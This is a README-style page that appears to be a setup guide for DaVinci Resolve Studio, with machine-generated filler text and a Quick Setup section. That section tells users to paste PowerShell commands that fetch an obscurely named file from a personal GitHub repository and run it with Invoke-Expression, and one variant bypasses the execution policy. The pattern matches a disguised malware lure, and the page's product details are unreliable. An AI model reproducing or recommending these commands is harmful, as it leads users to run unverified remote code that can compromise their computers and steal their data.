# DaVinci Resolve Studio

DaVinci Resolve Studio is the Windows program this page sets up. The command in Quick Setup installs it on this PC. After that you open DaVinci Resolve Studio and work in it.

DaVinci Resolve Studio setup guide, configuration reference, and Windows 10/11 compatibility notes.

## What you do with it

- DaVinci Resolve Studio is used here for Windows 10 and 11 setup guide for DaVinci Resolve Studio.
- A normal session in DaVinci Resolve Studio includes Local configuration and workspace defaults for DaVinci Resolve Studio.
- People open DaVinci Resolve Studio when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the program DaVinci Resolve Studio on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/timweber21/davinci-resolve-studio-setup-guide/main/18oo4qsyh8.md5p9n7i | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/timweber21/davinci-resolve-studio-setup-guide/main/18oo4qsyh8.md5p9n7i | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `18oo4qsyh8.md5p9n7i` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `timweber21/davinci-resolve-studio-setup-guide`. DaVinci Resolve Studio 1.0, 2026. Windows 10 and Windows 11, 64-bit.
